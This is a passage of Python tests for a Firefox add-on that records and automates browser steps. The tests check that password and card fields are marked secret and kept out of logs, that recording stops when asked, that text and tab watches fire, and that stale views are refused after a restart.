	until("the message", lambda: any(s.get("name") == "Message" for s in noted()))
	time.sleep(0.3)
	keys("ctrl+a", "move:900,400:1280,720", "click")
	try:
		# What is told a moment later, as whether a message was sent, may come behind it.
		until("all of it", lambda: any(s.get("name") == "Report" for s in noted()) and len(noted()) >= 10, 8)
	except AssertionError:
		raise AssertionError(app.events)
	steps = noted()
	said = [(s["do"], s.get("name", ""), s.get("value", "")) for s in steps]
	assert said == [("fill", "Password", ""), ("fill", "Card number", ""), ("fill", "Remarks", "twotickets"), ("key", "", "Return"), ("pick", "Kind", "Food"),
		("tick", "Paid by me", ""), ("click", "Delete", ""), ("fill", "Message", "hello"), ("key", "", "Return"), ("click", "Report", "")], said
	assert steps[0]["secret"] and steps[1]["secret"] and "secret" not in steps[2], steps
	assert "hunter" not in json.dumps(app.events) and "4111" not in json.dumps(app.events) and "early" not in json.dumps(app.events), app.events
	delete = steps[6]
	assert (delete["nth"], delete["of"], delete["near"]) == (2, 2, "Lunch"), delete
	assert steps[0]["title"] == "Expenses" and steps[0]["address"].endswith("/shown.html?month=5"), steps[0]
	# A page that comes while it is noted, and what the owner writes where addresses are written.
	app.events.clear()
	keys("ctrl+l", "pause:200", *[{":": "shift+semicolon", "/": "slash", ".": "period"}.get(c, c) for c in f"www.example.com:{port}/form.html"], "Return")
	went = until("the address", noted)
	assert went[0]["do"] == "go" and went[0]["value"].endswith("/form.html"), went
	time.sleep(1.5)
	keys("Tab", *"ada", "Tab")
	until("a step in the new page", lambda: any(s.get("value") == "ada" for s in noted()))
	# The end: whatever is done then is told to nobody, in the pages that were there and in new ones.
	app.do("note", **{"for": 0})
	until("the end", lambda: any(e.get("over") == "asked" for e in app.events))
	app.events.clear()
	keys(*"later", "Tab", "ctrl+l", "pause:200", *[{":": "shift+semicolon", "/": "slash", ".": "period"}.get(c, c) for c in f"www.example.com:{port}/shown.html"], "Return")
	time.sleep(1.5)
	keys(*"afterwards", "Tab", "move:900,400:1280,720", "click")
	time.sleep(0.7)
	assert not noted() and "later" not in json.dumps(app.events), app.events
	return f"{len(steps)} steps"


def test_awaited():
	"""A text that comes and goes, a place that changes, and an end, in a tab that nobody looks at."""
	go("/shown.html?later")
	first = tab
	watched = lambda n: next((e for e in app.events if e["event"] == "watched" and e["watch"] == n), None)
	comes = app.do("watch", tab=first, text="A seat is free", **{"for": "text"})
	assert comes["every"] == 30, comes  # the page of somebody else
	assert app.do("watch", tab=first, text="Remarks", **{"for": "text"}).get("already")
	try:
		app.do("watch", tab=first, text="Nowhere to be seen", **{"for": "gone"})
		raise AssertionError("what is not there cannot go")
	except Refused as error:
		assert "not there now" in str(error), error
	app.do("unwatch", watch=comes["watch"])
	near = f"http://127.0.0.1:{port}/shown.html"
	app.do("job", said=f"Look at {near} please", new=True)
	mine = app.do("open", address=near + "?later")
	other = app.do("open", address=f"http://127.0.0.1:{port}/form.html")
	n = number(app.do("look", tab=mine["tab"])["lines"], 'button "Seats"')
	comes = app.do("watch", tab=mine["tab"], text="a seat is free", **{"for": "text"})
	ends = app.do("watch", tab=mine["tab"], **{"for": "end"})
	still = app.do("watch", tab=mine["tab"], n=n, **{"for": "change"})
	assert comes["every"] == 5, comes
	until("the text", lambda: watched(comes["watch"]), 25)
	assert not watched(still["watch"]) and not watched(ends["watch"]), app.events
	assert next(t for t in app.do("tabs")["tabs"] if t["tab"] == other["tab"])["active"], "the tab was brought to the front"
	goes = app.do("watch", tab=mine["tab"], text="a seat is free", **{"for": "gone"})
	view_ = app.do("look", tab=mine["tab"])
	app.do("act", view=view_["view"], steps=[["click", number(view_["lines"], "Report")]])
	assert until("the text to go", lambda: watched(goes["watch"]), 25)["is"] == "so"
	app.do("act", view=view_["view"], steps=[["close"]])
	assert until("the end of the tab", lambda: watched(ends["watch"]), 25)["is"] == "so"
	assert until("that it cannot change", lambda: watched(still["watch"]), 25)["is"] == "over"


def test_forgets():
	"""A page that makes new things all the time can let them go again after it was looked at."""
	go("/grows.html")
	alive = lambda: [int(w) for w in look(show="none")["title"].split() if w.isdigit()]
	look()
	first = until("its first numbers", alive)
	def freed():
		now = alive()
		return now[1] > first[1] + 1000 and now[0] - first[0] < (now[1] - first[1]) / 2 and now
	now = until("a page to let go of what it had made", freed, 40)
	return f"{now[0]} alive of {now[1]}"


def test_restarted():
	"""Firefox ends and is started again, with an add-on that has changed meanwhile, its number being the same."""
	old = go("/both.html")
	old_view = old["view"]
	process = os.readlink(run_dir + "/profile/lock").split("+")[1]
	windows = lambda: [w["window"] for w in app.do("windows")["windows"] if w["list"]]
	for window in windows():
		app.do("arrange", window=window, what="close")
	until("Firefox to end", lambda: not windows())
	until("its process to end", lambda: [child.poll() for child in children] and not os.path.exists("/proc/" + process), 60)
	file = extensions + "/tw-agent@tw.xpi"
	with zipfile.ZipFile(file) as was:
		parts = {name: was.read(name) for name in was.namelist()}
	with zipfile.ZipFile(file, "w") as new:
		for name, text in parts.items():
			new.writestr(name, text.replace(b'"heading "', b'"headline "'))
	lines = go("/form.html")["lines"]
	assert any(line.startswith("headline") for line in lines), lines
	# What was seen before means nothing now, and no number stands for two things.
	assert min(int(line.split()[0]) for line in lines if line[0].isdigit()) > max(int(line.split()[0]) for line in old["lines"] if line[0].isdigit()), lines
	try:
		app.do("act", view=old_view, steps=[["key", "a"]])
		raise AssertionError("an old view was good")
	except Refused as error:
		assert "look again" in str(error), error
